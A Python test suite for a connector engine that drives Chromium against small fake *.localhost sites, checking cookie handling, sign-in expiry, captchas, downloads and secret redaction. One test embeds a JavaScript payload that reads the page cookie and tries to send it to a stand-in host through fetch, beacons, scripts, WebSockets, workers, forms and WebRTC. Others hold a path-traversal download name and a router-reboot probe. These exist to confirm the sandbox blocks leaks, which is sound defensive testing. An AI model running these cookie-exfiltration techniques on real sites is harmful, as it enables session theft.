"""O navegador de um conector, com Chromium de verdade e sites pequenos em *.localhost. Sem Playwright nesta máquina, só os primeiros rodam."""

from __future__ import annotations

import asyncio
import importlib.util
import json
import os
import socket
import subprocess
import tempfile
import textwrap
import time
import unittest
import unittest.mock
from pathlib import Path
from typing import Any

from racky.engine import browser, worker
from tests.helpers import FakeServer, Seen
from tests.live.world.business import Business
from tests.live.world.carrier import Carrier, Visit

SECRET = "f3a9c1d27b8e4650f3a9c1d27b8e4650"
AGENT = "Mozilla/5.0 (Macintosh) Version/26.0 Safari/605.1.15"


def chromium() -> str:
    """Por que não dá para abrir o Chromium aqui; "" = dá."""
    if importlib.util.find_spec("playwright") is None:
        return "Playwright is not installed for this Python"
    from playwright.sync_api import sync_playwright
    with sync_playwright() as play:
        return "" if Path(play.chromium.executable_path).exists() else "Chromium is not installed"


MISSING = chromium()


class Visits(unittest.TestCase):
    def setUp(self) -> None:
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.root = Path(folder.name).resolve()
        self.scratch = self.root / "scratch"
        self.scratch.mkdir()
        (self.root / "code").mkdir()

    def site(self, answer: Any) -> FakeServer:
        """Um site em `http://shop.localhost:<porta>`; `at` é o endereço com esse nome."""
        server = FakeServer(answer)
        server.__enter__()
        self.addCleanup(server.__exit__)
        return server

    def fetch(self, body: str, hosts: list[str], *, start: str = "", seconds: float = 90, cookies: list[Any] = [], file: str = "", **config: Any) -> list[dict[str, Any]]:
        code = "import json\ndef fetch(ctx):\n    with ctx.browser() as page:\n" + textwrap.indent(textwrap.dedent(body).strip(), "        ") + "\n"
        (self.root / "code" / "connector.py").write_text(file or code)
        (self.root / "code" / "connector.json").write_text(json.dumps({"auth": {"session": {"start": start}} if start else {}}))
        job = {"do": "fetch", "folder": str(self.root / "code"), "file": "connector.py", "node": {"id": "site", "config": config}, "hosts": hosts, "gives": {"rows": {}},
               "scratch": str(self.scratch), "deadline": time.time() + seconds, "connection": "portal" if start else None,
               "access": {"cookies": cookies, "agent": AGENT, "hide": [one["value"] for one in cookies]}}
        return list(worker.execute(job))

    def rows(self, messages: list[dict[str, Any]]) -> list[dict[str, Any]]:
        self.assertIn("done", messages[-1], messages[-1])
        return [row for message in messages if "page" in message for table in message["page"]["tables"].values() for row in table["rows"]]

    def error(self, messages: list[dict[str, Any]], kind: str) -> str:
        self.assertIn("error", messages[-1], messages)
        self.assertEqual(messages[-1]["error"]["kind"], kind, messages[-1])
        return messages[-1]["error"]["text"]

    def evidence(self) -> str:
        """Tudo que ficou para quem conserta, num texto só."""
        self.assertTrue((self.scratch / "evidence" / "page.png").read_bytes().startswith(b"\x89PNG"))
        return "".join((self.scratch / "evidence" / name).read_text("utf-8") for name in ("page.html", "requests.json"))


def cookie(value: str, host: str, name: str = "session") -> dict[str, Any]:
    return {"name": name, "value": value, "domain": host, "path": "/", "expires": -1, "httpOnly": True, "secure": False, "sameSite": "Lax"}


def named(server: FakeServer, name: str) -> str:
    return server.url.replace("127.0.0.1", f"{name}.localhost")


def host(address: str) -> str:
    return address.partition("//")[2]


class WithoutABrowser(Visits):
    def test_a_node_that_runs_as_a_function_is_told_what_to_change(self) -> None:
        with unittest.mock.patch.object(browser.importlib, "import_module", side_effect=ImportError):
            said = self.error(self.fetch("pass", ["portal.example"]), "stop")
        self.assertEqual(said, 'This step needs a browser. Set "runs": "browser" on this node.')

    def test_a_step_without_hosts_has_nowhere_to_go(self) -> None:
        self.assertIn('"hosts"', self.error(self.fetch("pass", []), "stop"))


@unittest.skipIf(MISSING, MISSING)
class WhatTheSiteLeaves(Visits):
    def test_the_cookies_and_the_answers_come_back_at_the_end_also_when_it_fails(self) -> None:
        def answer(seen: Any) -> tuple:
            if seen.path == "/api":
                return 200, {"rows": [{"id": 1}], "said": seen.headers["cookie"]}, {"set-cookie": "session=the-second-value-22; Path=/; HttpOnly"}
            return 200, "<p>hello</p><script>fetch('/api')</script>", {"content-type": "text/html"}
        site = self.site(answer)
        address = named(site, "shop")
        for end in ("yield {'rows': []}", "ctx.stop('enough the-second-value-22')"):
            code = f'''
import json
def fetch(ctx):
    with ctx.browser() as page:
        with page.expect_response("**/api"):
            page.goto("{address}/")
        page.wait_for_load_state("networkidle")
        {end}
'''
            job = {"do": "fetch", "run": 3, "folder": str(self.root / "code"), "file": "connector.py", "node": {"id": "site", "config": {}}, "hosts": [host(address)],
                   "gives": {"rows": {}}, "scratch": str(self.scratch), "deadline": time.time() + 90, "connection": "portal",
                   "access": {"cookies": [cookie("the-first-value-1", "shop.localhost")], "agent": AGENT, "hide": ["the-first-value-1"]}}
            (self.root / "code" / "connector.py").write_text(code)
            (self.root / "code" / "connector.json").write_text(json.dumps({"auth": {"session": {"start": f"{address}/login"}}}))
            messages = list(worker.execute(job))
            last = messages[-1].get("done") or messages[-1]["error"]
            self.assertEqual([(one["name"], one["value"], one["domain"]) for one in last.pop("cookies")], [("session", "the-second-value-22", "shop.localhost")])
            self.assertEqual([one["body"] for one in last["answers"] if one["url"].endswith("/api")], [{"rows": [{"id": 1}], "said": "session=••••"}])
            self.assertNotRegex(json.dumps(messages), "the-(first|second)-value")


@unittest.skipIf(MISSING, MISSING)
class ACarrierWithoutAnAPI(Visits):
    """O site do mundo de mentira: login, sessão em cookie e uma lista que só aparece com JavaScript."""

    READ = """
        page.goto(ctx.config["url"] + "/envios")
        page.wait_for_selector("table tbody tr", timeout=ctx.config.get("patience", 30_000))
        yield {"rows": [{"line": one} for one in page.locator("table tbody tr").all_inner_texts()]}
    """

    def setUp(self) -> None:
        super().setUp()
        self.carrier = Carrier(Business())
        self.carrier.up()
        self.addCleanup(self.carrier.down)
        self.carrier._visits[SECRET] = Visit(signed_in=True)
        self.about = {"hosts": [self.carrier.host], "start": self.carrier.url + "/entrar", "url": self.carrier.url, "cookies": [cookie(SECRET, self.carrier.host, "andorim_sessao")]}

    def test_the_kept_sign_in_opens_the_page_and_its_script_draws_the_rows(self) -> None:
        messages = self.fetch(self.READ, **self.about)
        rows = self.rows(messages)
        self.assertEqual(len(rows), 25)
        self.assertRegex(rows[0]["line"], r"^AND\d{9}\tNW-00\d{4}")
        told = [one["url"] for message in messages for one in message.get("page", {}).get("requests", ())]
        self.assertIn(self.carrier.url + "/portal/api/envios", told)
        self.assertEqual(self.carrier.failures, [])

    def test_the_sign_in_page_itself_does_not_say_that_the_sign_in_is_over(self) -> None:
        def look(address: str, landed: str = "") -> str:
            job = {"do": "test", "function": "site", "folder": str(self.root / "code"), "file": "racky_site.py", "hosts": [self.carrier.host], "connection": "portal",
                   "node": {"id": "site", "config": {"address": self.carrier.url + address, "landed": landed and self.carrier.url + landed}},
                   "scratch": str(self.scratch), "deadline": time.time() + 90,
                   "access": {"cookies": self.about["cookies"], "agent": AGENT, "hide": [SECRET]}}
            last = list(worker.execute(job))[-1]
            return f'{last["error"]["kind"]}: {last["error"]["text"]}' if "error" in last else "opened"
        (self.root / "code" / "racky_site.py").write_text("from racky.engine.browser import site\n")
        (self.root / "code" / "connector.json").write_text(json.dumps({"auth": {"session": {"start": self.carrier.url}}}))
        self.assertRegex(look("/entrar", "/envios"), r"^stop: .*/entrar shows the sign-in form.*took the person to .*/envios: open that one\.$")
        self.assertRegex(look("/entrar"), r"^stop: .*Open a page that is only for people who are signed in\.$")
        self.assertEqual(look("/envios", "/envios"), "opened")
        self.carrier.expire_sessions()
        self.assertEqual(look("/envios", "/envios"), "sign_in: portal.andorim.localhost asked to sign in again.")

    def test_a_sign_in_that_expired_asks_the_person_and_leaves_what_the_page_showed(self) -> None:
        self.carrier.expire_sessions()
        said = self.error(self.fetch(self.READ, **self.about, patience=1000), "sign_in")
        self.assertEqual(said, "portal.andorim.localhost asked to sign in again.")
        kept = self.evidence()
        self.assertIn('type="password"', kept)
        self.assertIn("/entrar", kept)
        self.assertNotIn(SECRET, kept)
        self.assertNotRegex(kept, r'name="_token"[^>]*value=')

    def test_reading_nothing_from_the_sign_in_page_is_not_an_empty_day(self) -> None:
        self.carrier.expire_sessions()
        self.error(self.fetch('page.goto(ctx.config["url"] + "/envios")\nyield {"rows": [{"a": 1} for _ in page.locator("table tbody tr").all()]}', **self.about), "sign_in")

    def test_a_new_look_is_a_problem_of_the_code_with_the_line_and_the_new_page(self) -> None:
        self.carrier.change_layout()
        messages = self.fetch(self.READ.replace("table tbody tr", "table.lista tbody tr td.codigo"), **self.about, patience=1500)
        self.assertIn("Timeout", self.error(messages, "bug"))
        self.assertEqual((messages[-1]["error"]["file"], messages[-1]["error"]["line"]), ("connector.py", 5))
        kept = self.evidence()
        self.assertIn("/api/v2/remessas", kept)
        self.assertNotIn(SECRET, kept)


@unittest.skipIf(MISSING, MISSING)
class WhatLeavesTheBrowser(Visits):
    def setUp(self) -> None:
        super().setUp()
        self.enterContext(unittest.mock.patch.dict(os.environ, {"RACKY_CONTROL_DEV": "1"}))  # um `*.localhost` vale por um endereço com https

    def test_nothing_of_the_page_reaches_another_address(self) -> None:
        """Cada jeito que uma página tem de mandar algo para fora, com o cookie dentro."""
        calls = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.addCleanup(calls.close)
        calls.bind(("127.0.0.1", 0))
        calls.setblocking(False)
        outside = self.site(lambda seen: (200, "window.lib = 'loaded'", {"content-type": "text/javascript", "access-control-allow-origin": "*"}))
        other = named(outside, "other")
        tricks = f"""
            const data = document.cookie.split('=')[1], to = '{other}/leak';
            fetch(to + '?a=' + data).catch(() => 0);
            fetch(to, {{method: 'POST', body: data, mode: 'no-cors'}}).catch(() => 0);
            navigator.sendBeacon(to, data);
            new Image().src = to + '/image?' + data;
            for (const [kind, name] of [['script', 'src'], ['link', 'href'], ['iframe', 'src']]) {{
              const one = document.createElement(kind); one.rel = 'stylesheet'; one[name] = to + '/' + kind + '?' + data; document.body.append(one);
            }}
            const again = document.createElement('script'); again.src = '{other}/lib.js?v=1&n=2' + data; document.body.append(again);
            new WebSocket(to.replace('http', 'ws') + '?' + data);
            new Worker(URL.createObjectURL(new Blob(["fetch('" + to + "/worker?" + data + "').catch(() => 0)"])));
            const form = document.createElement('form'); form.method = 'POST'; form.action = to; form.target = 'hole'; document.body.append(form);
            const hole = document.createElement('iframe'); hole.name = 'hole'; document.body.append(hole); form.submit();
            window.open(to + '/window?' + data);
            const call = new RTCPeerConnection({{iceServers: [{{urls: 'stun:127.0.0.1:{calls.getsockname()[1]}'}}]}});
            call.createDataChannel('x'); call.createOffer().then(one => call.setLocalDescription(one));
        """
        page = f'<script src="{other}/lib.js?v=1&amp;n=2"></script><p id=ready>hi</p><script>{tricks}</script>'
        shop = self.site(lambda seen: (302, "", {"location": other + "/redirect?" + SECRET}) if seen.path == "/away" else
                         (200, page, {"content-type": "text/html", "set-cookie": f"open={SECRET}"}))
        at = named(shop, "shop")
        rows = self.rows(self.fetch("""
            page.goto(ctx.config["url"])
            page.wait_for_timeout(2500)
            lib = page.evaluate("window.lib")
            tried = []
            for there in (ctx.config["other"] + "/leak/typed", ctx.config["url"] + "/away"):
                for go in (page.goto, page.request.get):
                    try:
                        go(there, timeout=5000)
                        tried.append("opened " + there)
                    except Exception:
                        tried.append("no")
            yield {"rows": [{"lib": lib, "tried": tried}]}
        """, [host(at)], url=at, other=other))
        self.assertEqual(rows, [{"lib": "loaded", "tried": ["no"] * 4}])
        self.assertEqual([(seen.method, seen.path, seen.query) for seen in outside.seen], [("GET", "/lib.js", {"v": "1", "n": "2"})])
        self.assertNotIn(SECRET, str(outside.seen))
        self.assertFalse({"cookie", "referer", "origin"} & outside.seen[0].headers.keys())
        with self.assertRaises(BlockingIOError):
            calls.recv(1)

    def test_a_page_does_not_drive_what_is_near_the_browser(self) -> None:
        """O roteador da casa, o painel de outro programa, o endereço de onde uma nuvem dá credencial: nenhum deles é um arquivo de uma página."""
        near = self.site(lambda seen: (200, "window.router = 'answered'", {"content-type": "text/javascript"}))
        far = self.site(lambda seen: (302, "", {"location": near.url + "/moved"}))
        page = f'<script src="{near.url}/reboot?now=1"></script><script src="{named(far, "other")}/lib.js"></script><p id=ready>hi</p>'
        at = named(self.site(lambda seen: (200, page, {"content-type": "text/html"})), "shop")
        rows = self.rows(self.fetch("""
            page.goto(ctx.config["url"])
            page.wait_for_timeout(500)
            yield {"rows": [{"router": page.evaluate("window.router || 'silent'")}]}
        """, [host(at)], url=at))
        self.assertEqual((rows, near.seen, len(far.seen)), ([{"router": "silent"}], [], 1))

    def test_the_site_gets_its_cookies_and_the_browser_the_person_signed_in_with(self) -> None:
        shop = self.site(lambda seen: (200, "<p>hi", {"content-type": "text/html"}))
        at = named(shop, "shop")
        self.rows(self.fetch('page.goto(ctx.config["url"])\nyield {"rows": [{"a": 1}]}', [host(at)], start=at + "/login", url=at,
                             cookies=[cookie(SECRET, "shop.localhost"), cookie("of-another-site-00001", "other.localhost")]))
        self.assertEqual((shop.seen[0].headers["cookie"], shop.seen[0].headers["user-agent"]), (f"session={SECRET}", AGENT))

    def test_a_site_that_moved_says_where_it_went(self) -> None:
        shop = self.site(lambda seen: (302, "", {"location": "http://new-shop.localhost:9/"}))
        said = self.error(self.fetch('page.goto(ctx.config["url"])\nyield {}', [host(shop.url)], url=shop.url), "stop")
        self.assertEqual(said, '127.0.0.1 sent the browser to new-shop.localhost, which is not in the "hosts" of this connector.')

    def test_a_sign_in_that_lives_somewhere_else_is_still_a_sign_in(self) -> None:
        shop = self.site(lambda seen: (302, "", {"location": "http://accounts.localhost:9/oauth/authorize?state=1"}))
        self.error(self.fetch('page.goto(ctx.config["url"])\nyield {}', [host(shop.url)], url=shop.url, start=shop.url + "/", cookies=[cookie(SECRET, "127.0.0.1")]), "sign_in")


@unittest.skipIf(MISSING, MISSING)
class WhatGoesWrong(Visits):
    def test_a_download_lands_in_the_working_folder(self) -> None:
        def answer(seen: Seen) -> tuple[Any, ...]:
            if seen.path == "/report.csv":
                return 200, "day,total\n1,20\n", {"content-type": "text/csv", "content-disposition": 'attachment; filename="../../report.csv"'}
            return 200, '<a href="/report.csv">Export</a>', {"content-type": "text/html"}
        shop = self.site(answer)
        rows = self.rows(self.fetch("""
            page.goto(ctx.config["url"])
            with page.expect_download() as waiting:
                page.get_by_text("Export").click()
            path = waiting.value.path()
            yield {"rows": [{"path": str(path), "text": path.read_text()}]}
        """, [host(shop.url)], url=shop.url))
        self.assertEqual(rows[0]["text"], "day,total\n1,20\n")
        self.assertIn(self.scratch, Path(rows[0]["path"]).resolve().parents)

    def test_a_slow_site_is_tried_again_later_and_does_not_eat_the_time_of_the_run(self) -> None:
        shop = self.site(lambda seen: (time.sleep(6), (200, "late"))[1])
        began = time.monotonic()
        said = self.error(self.fetch('page.goto(ctx.config["url"], timeout=1500)\nyield {}', [host(shop.url)], url=shop.url), "retry")
        self.assertEqual(said, "127.0.0.1 did not answer.")
        self.assertLess(time.monotonic() - began, 60)

    def test_a_site_that_is_down_is_not_a_site_that_changed(self) -> None:
        shop = self.site(lambda seen: (503, "Back soon", {"retry-after": "120"}))
        messages = self.fetch('page.goto(ctx.config["url"])\npage.wait_for_selector("table", timeout=500)\nyield {}', [host(shop.url)], url=shop.url)
        self.assertEqual(self.error(messages, "retry"), "127.0.0.1 answered 503.")
        self.assertEqual(messages[-1]["error"]["after"], 120)

    def test_a_captcha_is_for_the_person(self) -> None:
        shop = self.site(lambda seen: (403, '<div class="h-captcha" style="height:80px">Are you human?</div>', {"content-type": "text/html"}))
        said = self.error(self.fetch('page.goto(ctx.config["url"])\nyield {"rows": []}', [host(shop.url)], url=shop.url), "stop")
        self.assertIn("asked for a captcha, and Racky never answers one", said)

    def test_a_page_with_a_quiet_captcha_script_works(self) -> None:
        page = '<p id=price>10</p><div class="g-recaptcha" data-size="invisible" style="height:60px"></div>'
        shop = self.site(lambda seen: (200, page, {"content-type": "text/html"}))
        self.assertEqual(self.rows(self.fetch('page.goto(ctx.config["url"])\nyield {"rows": [{"price": page.inner_text("#price")}]}', [host(shop.url)], url=shop.url)), [{"price": "10"}])

    def test_nothing_is_left_running_even_when_the_run_is_dropped_in_the_middle(self) -> None:
        shop = self.site(lambda seen: (200, "<p>hi", {"content-type": "text/html"}))
        code = 'def fetch(ctx):\n    with ctx.browser() as page:\n        page.goto(ctx.config["url"])\n        yield {"rows": [{"a": 1}]}\n        yield {"rows": [{"a": 2}]}\n'
        (self.root / "code" / "connector.py").write_text(code)
        messages = worker.execute({"do": "fetch", "folder": str(self.root / "code"), "file": "connector.py", "node": {"id": "x", "config": {"url": shop.url}},
                                   "hosts": [host(shop.url)], "gives": {"rows": {}}, "scratch": str(self.scratch), "deadline": time.time() + 60})
        self.assertIn("page", next(messages))
        self.assertTrue(children())
        messages.close()
        until = time.monotonic() + 5
        while children() and time.monotonic() < until:  # um programa que recebeu a ordem de sair ainda leva um instante
            time.sleep(0.02)
        self.assertEqual(children(), [])
        self.assertIsNone(asyncio._get_running_loop())  # senão o próximo pedido deste processo não abre navegador nenhum


@unittest.skipIf(MISSING, MISSING)
class WhatASiteAsksFor(Visits):
    def test_the_request_with_the_rows_comes_first_and_carries_no_credential(self) -> None:
        orders = [{"id": number, "total": 10 * number} for number in range(30)]
        page = """<title>Orders</title><script>
            fetch('/api/me?token=abcdefabcdef').then(() => 0);
            setTimeout(() => fetch('/api/orders?page=1&size=30', {method: 'POST', headers: {'x-csrf-token': 'q'}, body: '{"csrf_token":"zzzzzzzzz","status":"open"}'}), 300);
            fetch('http://tracker.localhost/collect').catch(() => 0);
        </script>"""

        def answer(seen: Seen) -> tuple[Any, ...]:
            return {"/api/me": (200, {"name": "Ana", "access_token": SECRET, "session": "s-1234567"}), "/api/orders": (200, {"data": {"items": orders}})}.get(
                seen.path, (200, page, {"content-type": "text/html"}))
        shop = self.site(answer)
        file = "from racky.engine.browser import site\n"
        (self.root / "code" / "connector.json").write_text("{}")
        (self.root / "code" / "look.py").write_text(file)
        messages = list(worker.execute({"do": "test", "function": "site", "folder": str(self.root / "code"), "file": "look.py", "node": {"id": "x", "config": {"address": shop.url + "/orders"}},
                                        "hosts": [host(shop.url)], "scratch": str(self.scratch), "deadline": time.time() + 90}))
        self.assertIn("done", messages[-1], messages[-1])
        found = next(message["value"] for message in messages if "value" in message)
        first, second = found["requests"]
        self.assertEqual((first["method"], first["address"], first["rows"], first["headers"]), ("POST", shop.url + "/api/orders?page=1&size=30", 30, ["x-csrf-token"]))
        self.assertTrue(first["piece"].startswith('{"data":{"items":[{"id":0,"total":0}'), first["piece"])
        self.assertIn('"status":"open"', first["sent"])
        self.assertEqual(second["address"], shop.url + "/api/me?token=••••")
        self.assertEqual(found["refused"], ["tracker.localhost"])
        for secret in (SECRET, "zzzzzzzzz", "abcdefabcdef", "s-1234567"):
            self.assertNotIn(secret, json.dumps(found) + self.evidence())


def children() -> list[str]:
    """Os programas que este processo abriu e ainda estão de pé."""
    listed = subprocess.run(["/bin/ps", "-axo", "pid=,ppid=,comm="], capture_output=True, text=True, check=True).stdout.splitlines()
    return [line for line in listed if line.split()[1] == str(os.getpid()) and not line.split(None, 2)[2].endswith("ps")]


if __name__ == "__main__":
    unittest.main()
